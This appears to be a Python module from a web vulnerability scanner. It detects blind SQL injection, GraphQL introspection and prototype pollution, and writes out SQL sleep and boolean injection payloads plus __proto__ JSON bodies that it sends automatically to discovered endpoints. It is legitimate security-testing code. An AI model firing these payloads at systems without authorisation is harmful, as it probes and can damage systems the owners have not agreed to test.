"""Modern attack modules: blind/time-based SQLi, GraphQL introspection, and
prototype pollution.

These target the classes that error-based detectors miss:

* **Blind SQLi** — the majority of real SQL injection is blind (no error
  string, no reflection). Time-based detection measures the response delay of
  a sleep canary against a baseline; a confirmed finding requires a measurable
  delay, so reflection noise cannot cause a false positive.
* **GraphQL introspection** — modern APIs expose ``/graphql``; introspection
  disclosure leaks the whole schema (fields, types, queries).
* **Prototype pollution** — JSON bodies that merge ``__proto__`` /
  ``constructor.prototype`` into a shared object.

All findings remain evidence-driven: no exploitation, no data exfiltration,
benign detection canaries only.
"""

from __future__ import annotations

import json
import re
import time
from urllib.parse import urlencode

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# Blind / time-based SQL injection
# ---------------------------------------------------------------------------

# Sleep canaries per DB engine. Each payload sleeps ~SLEEP_SECONDS on a
# vulnerable sink. A canary is only ever tried against its matching engine —
# firing MySQL `SLEEP()` at a SQLite backend is how the old detector produced
# false positives.
SLEEP_SECONDS = 3.0
# A hit needs a large, repeatable delta over BOTH the benign baseline and a
# negative-control payload (same shape, sleep function neutralized). The
# absolute floor is below SLEEP_SECONDS because proxies/statement timeouts
# can truncate a 3s sleep; the sandwich (slow, fast-control, slow) is what
# carries the proof, not the exact duration.
DELAY_THRESHOLD = 1.4
CONTROL_TOLERANCE = 0.75  # control must stay within baseline + this

DB_PAYLOADS: dict[str, list[str]] = {
    "mysql": ["' AND SLEEP(3)-- -", "1 AND SLEEP(3)", '" AND SLEEP(3)-- -',
              "1' AND SLEEP(3)#"],
    "postgres": ["'; SELECT pg_sleep(3)--", "' AND 1=(SELECT 1 FROM pg_sleep(3))--",
                 "1 AND 1=(SELECT 1 FROM pg_sleep(3))"],
    "mssql": ["'; WAITFOR DELAY '0:0:3'--", "1; WAITFOR DELAY '0:0:3'--"],
    # SQLite has no sleep function — time-based blind detection is not
    # applicable; error-based SQLi covers it (SQLite happily reveals errors).
}

# Error-string signatures used to fingerprint the backend DBMS.
DB_ERROR_SIGNATURES = [
    ("sqlite", "SQLITE_ERROR"),
    ("sqlite", "sqlite error"),
    ("sqlite", "sqlite3."),
    ("postgres", "PostgreSQL"),
    ("postgres", "syntax error at or near"),
    ("postgres", "PG::"),
    ("mysql", "You have an error in your SQL syntax"),
    ("mysql", "MySQL"),
    ("mysql", "MariaDB"),
    ("mssql", "Microsoft SQL Server"),
    ("mssql", "Unclosed quotation mark"),
]


def _timed_get(client: HttpClient, url: str) -> float:
    t0 = time.monotonic()
    client.get(url, headers={"Cache-Control": "no-cache"})
    return time.monotonic() - t0


# Probes that reliably break SQL syntax (and thus surface the DBMS error
# string). A bare `'` often does NOT error (it balances inside a LIKE clause),
# which is why the fingerprint needs a syntactically-breaking value.
FINGERPRINT_PROBES = ["1' ORDER BY 1--", "1\" ORDER BY 1--", "1'; SELECT 1--"]

# Paths whose name implies a DB query — the endpoints that actually reveal a
# DBMS error string. Probed first so the fingerprint doesn't waste requests on
# non-SQL endpoints (e.g. static JSON collections).
SQL_PATH_HINTS = re.compile(
    r"search|query|find|lookup|product|item|user|login|list|catalog|filter|"
    r"order|basket|account", re.I)


def _fingerprint_db(client: HttpClient, base: str, surface: list[dict]) -> str | None:
    """Best-effort DBMS fingerprint by eliciting a SQL error on a few sinks."""
    ordered = sorted(surface, key=lambda s: 0 if SQL_PATH_HINTS.search(s.get("path", "")) else 1)
    for sink in ordered[:20]:
        for param in (list(sink.get("params") or []) or ["q", "id"])[:2]:
            for probe in FINGERPRINT_PROBES:
                url = f"{base}{sink['path']}?{urlencode({param: probe})}"
                r = client.get(url)
                if r is None:
                    continue
                for db, sig in DB_ERROR_SIGNATURES:
                    if sig.lower() in r.text.lower():
                        return db
    return None


def _neutralize_sleep(payload: str) -> str:
    """Negative-control twin of a sleep payload: identical shape/length class,
    but the sleep primitive is renamed so no engine executes it. If the twin
    is also slow, the delay is load/WAF, not SQL evaluation."""
    out = payload
    for a, b in (("pg_sleep", "pg_sleex"), ("SLEEP", "SLEEX"),
                 ("WAITFOR", "WAITFOX")):
        out = out.replace(a, b)
    return out


def _timing_proof(baseline: float, slow_samples: list[float],
                  control_samples: list[float]) -> bool:
    """Timing sandwich: every sleep sample slow, every control fast."""
    if len(slow_samples) < 2 or not control_samples:
        return False
    return (min(slow_samples) - baseline >= DELAY_THRESHOLD
            and max(control_samples) - baseline <= CONTROL_TOLERANCE
            and min(slow_samples) - max(control_samples) >= DELAY_THRESHOLD)


# Boolean-based blind pairs: two independently-shaped TRUE conditions and two
# FALSE conditions. Proof = TRUE responses agree with each other, FALSE
# responses agree with each other, and the two groups differ (after echo
# normalization) — a single differing response is noise, not proof.
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' AND 1=1-- -", "' AND 1=2-- -"),
]


def _norm_body(text: str, payload: str) -> str:
    body = (text or "").replace(payload, "<P>")
    # Volatile numbers (counts/timestamps) must not manufacture a difference.
    return re.sub(r"\d+", "#", body)


def _boolean_proof(true_bodies: list[str], false_bodies: list[str]) -> bool:
    return (len(true_bodies) >= 2 and len(false_bodies) >= 2
            and len(set(true_bodies)) == 1 and len(set(false_bodies)) == 1
            and true_bodies[0] != false_bodies[0])



@register
class BlindSQLi(AttackModule):
    name = "blind_sqli"
    description = "Time-based blind SQL injection (DBMS-matched sleep canaries, consistent-timing proof)."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        saved_rate = ctx.client.rate_limit
        ctx.client.rate_limit = 0.0
        try:
            db = _fingerprint_db(ctx.client, base, ctx.surface)
            # A fingerprint from one endpoint does not prove every sink shares
            # that engine, and SQLite sinks still answer boolean-blind probes,
            # so never bail out on "sqlite": test the matched engine first,
            # then the rest, under the timing sandwich (a wrong-engine sleep
            # simply errors fast and cannot confirm).
            engines = ([db] if db in DB_PAYLOADS else []) + \
                [e for e in DB_PAYLOADS if e != db]
            # DB-shaped sinks first so a request budget cannot starve the
            # lookup/search endpoints blind SQLi actually lives on.
            sinks = sorted(
                (s for s in ctx.surface if s.get("path")),
                key=lambda s: 0 if SQL_PATH_HINTS.search(s["path"]) else 1)[:24]
            seen: set[tuple[str, str]] = set()
            for sink in sinks:
                params = list(dict.fromkeys(
                    sink.get("params") or ["q", "id", "search"]))[:3]
                for param in params:
                    if (sink["path"], param) in seen:
                        continue
                    seen.add((sink["path"], param))
                    # Hint sinks get every engine; the long tail only
                    # the fingerprinted one (wrong-engine sleeps are
                    # pure request cost).
                    sink_engines = engines if SQL_PATH_HINTS.search(
                        sink["path"]) else engines[:1]
                    hit = self._timing_hit(ctx, base, sink["path"], param,
                                           sink_engines)
                    if hit is None and SQL_PATH_HINTS.search(sink["path"]):
                        hit = self._boolean_hit(ctx, base, sink["path"], param)
                    if hit is not None:
                        findings.append(hit)
        finally:
            ctx.client.rate_limit = saved_rate
        return findings

    def _timing_hit(self, ctx, base, path, param, engines):
        benign = f"{base}{path}?{urlencode({param: 'pgblbase'})}"
        baseline = min(_timed_get(ctx.client, benign),
                       _timed_get(ctx.client, benign))
        if baseline > 2.0:
            return None  # endpoint already slow; timing cannot prove anything
        for engine in engines:
            for payload in DB_PAYLOADS[engine]:
                url = f"{base}{path}?{urlencode({param: payload})}"
                first = _timed_get(ctx.client, url)
                if first - baseline < DELAY_THRESHOLD:
                    continue
                # Sandwich: control twin must be fast, sleep must repeat.
                control_url = f"{base}{path}?{urlencode({param: _neutralize_sleep(payload)})}"
                control = _timed_get(ctx.client, control_url)
                second = _timed_get(ctx.client, url)
                if not _timing_proof(baseline, [first, second], [control]):
                    continue
                return Finding(confidence="confirmed",
                    title="Blind SQL injection (time-based, confirmed)",
                    severity="critical", category="sql-injection", endpoint=url,
                    description=(
                        f"Parameter `{param}` delayed the response twice "
                        f"({first:.2f}s, {second:.2f}s vs {baseline:.2f}s baseline) "
                        f"for a {engine} sleep canary, while the neutralized "
                        f"control twin answered in {control:.2f}s — the value "
                        "reaches a SQL query and is evaluated as code."),
                    remediation="Use parameterized queries / prepared statements; never concatenate input into SQL.",
                    evidence=Evidence(method="GET", url=url, status=200,
                        response_body=(
                            f"baseline={baseline:.2f}s sleep=[{first:.2f}s,{second:.2f}s] "
                            f"control={control:.2f}s engine={engine}")),
                    tags=["sqli", "blind", "time-based"])
        return None

    def _boolean_hit(self, ctx, base, path, param):
        true_bodies, false_bodies, last_url = [], [], ""
        for true_p, false_p in BOOLEAN_PAIRS:
            for payload, bucket in ((true_p, true_bodies), (false_p, false_bodies)):
                url = f"{base}{path}?{urlencode({param: payload})}"
                r = ctx.client.get(url)
                if r is None or r.status_code != 200:
                    return None
                bucket.append(_norm_body(r.text, payload))
                last_url = url
        if not _boolean_proof(true_bodies, false_bodies):
            return None
        return Finding(confidence="confirmed",
            title="Blind SQL injection (boolean-based, confirmed)",
            severity="critical", category="sql-injection", endpoint=last_url,
            description=(
                f"Parameter `{param}` answers TRUE SQL conditions one way and "
                "FALSE conditions another, consistently across two "
                "independently-shaped condition pairs (echo-normalized) — "
                "the value is evaluated inside a SQL query."),
            remediation="Use parameterized queries / prepared statements; never concatenate input into SQL.",
            evidence=Evidence(method="GET", url=last_url, status=200,
                response_body=(f"true_len={len(true_bodies[0])} "
                               f"false_len={len(false_bodies[0])} pairs=2")),
            tags=["sqli", "blind", "boolean-based"])


# ---------------------------------------------------------------------------
# GraphQL introspection / schema disclosure
# ---------------------------------------------------------------------------

GRAPHQL_PATHS = ("/graphql", "/graphiql", "/v1/graphql", "/api/graphql", "/gql",
                 # Discovery research additions: the common alternate consoles.
                 "/graphql/console", "/playground", "/altair", "/graph", "/query")
INTROSPECTION_QUERY = (
    '{"query":"query{__schema{queryType{name}types{name}}}\n","variables":{}}'
)
GRAPHQL_MARKERS = ("__schema", "queryType", "mutationType")


@register
class GraphQLIntrospection(AttackModule):
    name = "graphql"
    description = "GraphQL introspection / schema disclosure on common endpoint paths."
    category = "broken-access-control"
    owasp = ["A01", "A05"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for path in GRAPHQL_PATHS:
            url = f"{base}{path}"
            resp = ctx.client.post(url, data=INTROSPECTION_QUERY,
                                   headers={"Content-Type": "application/json"})
            if resp is None:
                continue
            # A GET on the endpoint that returns a GraphQL landing page is also
            # a signal (graphiql).
            if any(m in resp.text for m in GRAPHQL_MARKERS):
                findings.append(Finding(confidence="suspected", 
                    title="GraphQL introspection enabled (schema disclosure)",
                    severity="medium",
                    category="broken-access-control",
                    endpoint=url,
                    description=(
                        "An unauthenticated introspection query returned the schema "
                        "(`__schema`/`queryType`), exposing the full API type graph to "
                        "attackers — the entry point for BOLA/IDOR and injection on the API."
                    ),
                    remediation="Disable introspection in production; require auth for GraphQL endpoints.",
                    evidence=Evidence(
                        method="POST", url=url, status=resp.status_code,
                        request_body=INTROSPECTION_QUERY,
                        response_headers=dict(resp.headers),
                        response_body=resp.text[:400],
                    ),
                    tags=["graphql", "introspection", "api"],
                ))
                break
        return findings


# ---------------------------------------------------------------------------
# Prototype pollution
# ---------------------------------------------------------------------------

PROTO_PAYLOADS = [
    '{"__proto__":{"polluted":"pgprotopol"},"constructor":{"prototype":{"polluted":"pgprotopol"}}}',
    '{"a":"1","__proto__":{"polluted":"pgprotopol"}}',
]
PROTO_MARKERS = ("polluted", "pgprotopol", "__proto__")


@register
class PrototypePollution(AttackModule):
    name = "prototype_pollution"
    description = "Client/server-side prototype pollution via __proto__ in JSON bodies."
    category = "injection"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # JSON-accepting sinks: POST endpoints and paths that look API-ish.
        targets = {f"{base}{s['path']}" for s in ctx.surface if s["method"] in ("POST", "post")}
        for ep in ctx.endpoints:
            if "api" in ep.lower():
                targets.add(f"{base}{ep}")
        for url in targets:
            for payload in PROTO_PAYLOADS:
                resp = ctx.client.post(url, data=payload, headers={"Content-Type": "application/json"})
                if resp is None:
                    continue
                # A reflection of the polluted key/object in the response is
                # evidence the payload was merged into a live object.
                if any(m in resp.text for m in PROTO_MARKERS):
                    findings.append(Finding(
                        title="Prototype pollution (suspected)",
                        severity="high",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"A `__proto__` payload was reflected/merged in the response "
                            f"(`{payload[:60]}...`) — the app may merge attacker keys into a "
                            "shared object prototype."
                        ),
                        remediation="Validate JSON keys against an allow-list; use Object.create(null) or Object.freeze for shared objects.",
                        evidence=Evidence(
                            method="POST", url=url, status=resp.status_code,
                            request_body=payload,
                            response_headers=dict(resp.headers),
                            response_body=resp.text[:400],
                        ),
                        confidence="suspected",
                        tags=["prototype-pollution", "a03"],
                    ))
                    break
        return findings
